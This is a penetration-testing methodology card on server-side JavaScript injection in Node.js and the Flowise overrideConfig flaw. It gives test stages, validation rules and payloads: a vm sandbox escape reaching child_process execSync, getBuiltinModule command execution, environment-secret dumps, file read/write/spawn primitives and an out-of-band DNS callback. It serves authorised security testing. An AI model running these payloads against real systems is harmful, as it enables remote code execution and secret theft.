# Server-Side JavaScript Injection (Node.js)

`pentesting-web/server-side-javascript-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/server-side-javascript-injection.md)

> When a Node.js app builds and runs JavaScript from user input (eval/Function/vm), an attacker executes code with server privileges, reaching the filesystem, child_process, env secrets, and OS command execution directly, no victim needed.

## Fire when you see (fingerprints)
- Node.js app with calculators, formula/rule fields, filter/sort expressions, custom-script options
- JSON parsed with eval("(" + data + ")") instead of JSON.parse
- Arithmetic/type probes behave like JS (7*7=49, '7'+'7'=77, []+{}=[object Object])
- SyntaxError/ReferenceError in response when breaking out of a quoted string
- Flowise: POST /api/v1/prediction/<chatflow-id> accepting overrideConfig alongside question; Custom JS Function node


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a Node.js app that builds/runs JS from input — calculator/formula/rule/filter/sort-expression fields, a "custom script" option, JSON parsed with `eval("("+data+")")`, or a Flowise `POST /api/v1/prediction/<chatflow-id>` taking `overrideConfig` · *expect:* input lands in an eval/Function/vm sink (JS-shaped arithmetic, or SyntaxError on a quote break) · *→* pass: P1 · fail: class not present here, stop.
- [P0.2] controlled account + session; Burp proxy on; OAST/interactsh listener armed; capture a clean baseline (value + response body + timing) per candidate request. One Node process serves everyone → DoS payloads forbidden (Notes floor).

**P1 · Surface mapping**
- [P1.1] list every field computed/evaluated server-side (calculator/formula/rule/filter/sort-expression) + any JSON body that could be parsed via `eval("("+data+")")` instead of `JSON.parse`. One line per param.
- [P1.2] if Flowise: enumerate reachable chatflows containing a Custom JS Function node; check whether the prediction endpoint is unauthenticated and honors `overrideConfig.javascriptFunction`.

**P2 · Detection probes**
- [P2.1] *trigger:* param reaches an arithmetic/string context · *do:* send `7*7`, then `'7'+'7'`, then `[]+{}` (one var vs baseline) · *expect:* `49` / `77` / `[object Object]` — JS semantics · *→* pass: P3 · fail: P2.2.
- [P2.2] *trigger:* value sits inside a quoted string · *do:* break out with `'+(7*7)+'` or `"+(7*7)+"` · *expect:* `49` reflected, or a `SyntaxError`/`ReferenceError` in the response = input hits a JS parser · *→* pass: P3 · fail: P2.3.
- [P2.3] *trigger:* no clean reflected output · *do:* env probe `typeof process` / `process.version` / `JSON.stringify(process.versions)` · *expect:* `"object"` or a Node version string · *→* pass: P3 · fail: P2.4.
- [P2.4] *trigger:* fully blind · *do:* short busy-loop time probe (see Payloads, ≤3s) then OOB `require('dns').lookup('<uniq>.<oast>',…)` · *expect:* ~3s delay delta, or a DNS hit at OAST · *→* pass: P3 · fail: P2.5. *floor:* keep the loop ≤3s; never `while(1)`/`process.exit()`/`process.kill` on a shared process.
- [P2.5] *trigger:* Flowise chatflow with a Custom JS node · *do:* baseline `question` vs the `overrideConfig.javascriptFunction` return-value canary (see Payloads) · *expect:* `override-canary` surfaces in node output = request-time code replacement · *→* pass: P3 · fail: not overridable / patched (≥2.1.4).

**P3 · Confirmation**
- [P3.1] *do:* baseline vs one-changed-variable forcing a deterministic side effect — eval scope: `response.end('success')`; globals-only (`Function`/`vm`): read `process.version` via `process.getBuiltinModule` · *expect:* the exact controlled token/version in the response, absent from baseline · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *trigger:* exec confirmed, `require`/`response` in scope (eval) · *do:* `require('fs').readdirSync('.')` · *expect:* cwd listing · *→* pass: P4.2. *floor:* read-only, benign dir only.
- [P4.2] *trigger:* globals-only or vm context · *do:* resolve child_process for the sink type (globals-only: `process.getBuiltinModule('child_process')`; vm: constructor-chain escape — see Payloads) and run `execSync('id')` · *expect:* `uid=…` string · *→* pass: P4.3. *floor:* `id` only — no destructive/no-exfil commands without operator approval.
- [P4.3] *trigger:* exec confirmed · *do:* one secrets read `JSON.stringify(process.env)` · *expect:* env object returned · *→* capture ONE redacted key as proof, STOP · *floor:* do not exfil the full env off-host.

**P5 · Escalation & chaining**
- [P5.1] *trigger:* Flowise canary confirmed but 1.8.2 runs the node in a vm2 NodeVM allow-list · *do:* test for a sandbox escape / exposed host capability — do NOT claim host RCE from the canary alone · *expect:* escape → `child_process`, else severity caps at code-replacement · *→* ceiling = demonstrated.
- [P5.2] *trigger:* RCE confirmed, or direct eval absent · *do:* if MCP nodes present chain to Flowise CustomMCP RCE (Related CVE-2025-59528 / CVE-2025-8943); if the real sink is pollution/`$where` pivot to Related `prototype-pollution-to-rce.md` / `nosql-injection.md` · *expect:* a distinct confirmed RCE primitive · pivot: CustomMCP node or polluted-object reaching a Node internal.

**P6 · Validation (8-gate) & evidence**
- [P6.1] per rung capture: baseline req/resp, modified req/resp, the single changed variable, timing delta for blind, OAST log for OOB, raw `id`/version output + screenshot/HAR. Run the 8-gate. Severity = highest rung actually demonstrated (code-replacement < confirmed RCE); never infer RCE from a canary or a vm2-sandboxed result.

**P7 · Write-back**
- record confirmed / refuted (e.g. Flowise ≥2.1.4 patched, vm2 escape blocked) / blocked-by-control with the evidence path to this card's `## Live results` and engagement memory (refutations are first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays baseline vs the one-changed value and observes server-side JS EXECUTION — eval-context: `response.end('success')` returns the controlled token absent from baseline; globals-only (`Function`)/`vm`: `process.version`/`JSON.stringify(process.versions)` returns a Node version string via `process.getBuiltinModule` or the `this.constructor.constructor("return process")()` chain; then for the exec rung a unique-token OOB DNS/HTTP callback (`require('dns').lookup('<uniq>.<oast>',…)`) from the target egress OR benign `execSync('id')`→`uid=` output. Blind confirms via the OAST hit or ONE bounded (≤3s) busy-loop timing delta. The arithmetic/eval differential sets the floor; OOB/`uid=` sets the RCE ceiling — never claim host RCE from an arithmetic hit or a vm2-sandboxed canary alone.
- **Success shapes:** JS semantics `7*7`→`49`, `'7'+'7'`→`77`, `[]+{}`→`[object Object]`; quoted-string break-out `'+(7*7)+'`/`"+(7*7)+"`→`49` or a `SyntaxError`/`ReferenceError` reaching a JS parser; env probe `typeof process`→`"object"` / `process.version`; blind ≤3s loop delta or `dns.lookup` OAST hit (also via `process.mainModule.require`); exec — eval scope `require('child_process').execSync('id')`, globals-only `process.getBuiltinModule('child_process').execSync('id')`, vm `this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id")` → `uid=`/`gid=`; `require('fs').readdirSync('.')` cwd listing; `JSON.stringify(process.env)` secrets; Flowise `overrideConfig.javascriptFunction` return-value `override-canary` surfacing in node output = request-time code replacement (patched ≥2.1.4). A Flowise 1.8.2 vm2 NodeVM allow-listed canary confirms code-replacement ONLY, not `child_process`.
- **Benign proof (floor):** one Node process serves every user → NO `while(1)`/`process.exit()`/`process.kill` DoS payloads, timing loops ≤3s; exec rung = read-only `id` / unique-token OAST only (no destructive/exfil commands without operator approval); fs = benign dir listing; secrets = capture ONE redacted env key as proof then STOP (never exfil the full env off-host); operator-fired.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: direct eval/`Function`/`vm` RCE demonstrated (OOB token or per-OS `uid=`) = Critical; a Flowise override canary or a vm2-sandboxed result = code-replacement only (High-), never scored as host RCE until a sandbox escape is landed. Scored at the highest rung actually demonstrated.
- **Fallback:** clean deterministic oracle (arithmetic/eval differential + unique-token OOB callback / per-OS `uid=` output / one bounded timing delta).

**Dedup:** per-input · key = each field/parameter/JSON body reaching an `eval`/`Function`/`vm` sink (host + route-template + the param, e.g. each Flowise chatflow's `overrideConfig.javascriptFunction` on `/api/v1/prediction/<id>`) — each sink is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Change one thing vs baseline: arithmetic 7*7->49, string type probes
- String break-out: '+(7*7)+' or "+(7*7)+"
- Environment probes: typeof process, process.version, JSON.stringify(process.versions)
- Blind time-based: (function(){var t=Date.now();while(Date.now()<t+3000);})() (keep short)
- Blind OOB: require('dns').lookup('<uniq>.<oast>',function(){}) or via process.mainModule.require / process.getBuiltinModule
- Flowise: compare baseline response to harmless overrideConfig.javascriptFunction return-value canary


## Exploitation
- eval() sees local scope: body response.end('success') proves execution; require/response usable when in scope
- new Function()/Function() only see global scope: load modules via process.mainModule.require or process.getBuiltinModule('child_process') (Node 22.3.0 / 20.16.0+)
- vm.runInNewContext/runInContext/vm.Script escape: this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id").toString()
- fs ops: require('fs').readdirSync('.'), readFileSync(filename), writeFileSync(filename,data,'base64'), require('child_process').spawn(filename)
- Secrets: JSON.stringify(process.env)
- Flowise per-request override: overrideConfig.javascriptFunction replaces Custom JS node code for one request without changing saved flow (unauth needs unprotected prediction endpoint)


## Escalation
- process.mainModule.require('child_process').execSync('id').toString() for OS command execution from globals-only context
- vm sandbox escape via constructor chain reaches host Function -> real process -> child_process
- Flowise 1.8.2 runs node source in vm2 NodeVM with module allow-list: canary confirms code replacement, not direct child_process; host RCE needs sandbox escape/exposed capability


## Bypasses
- Function-constructor scope limitation bypassed via process.mainModule.require / process.getBuiltinModule
- vm module is explicitly not a security boundary; escape via host-origin object constructor chain


## Payloads
```
response.end('success')
this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id").toString()
process.getBuiltinModule('child_process').execSync('id').toString()
require('dns').lookup('<uniq>.<oast-domain>',function(){})
curl -X POST .../api/v1/prediction/<id> -d '{"question":"hello","overrideConfig":{"javascriptFunction":"return \"override-canary\";"}}'
```


## Tools
- curl
- OAST/interactsh-style OOB listener


## Notes
- One Node process serves every user: do NOT send while(1)/process.exit()/process.kill DoS payloads to real targets; keep timing probes short
- Flowise 2.1.4 patched the override flaw; check version and override policy; distinct from Flowise CustomMCP RCE CVE-2025-59528 / CVE-2025-8943


## Related
- nosql-injection.md
- ssti-server-side-template-injection/
- deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md
- AI/AI-MCP-Servers.md#flowise-mcp-workflow-rce-cve-2025-59528--cve-2025-8943
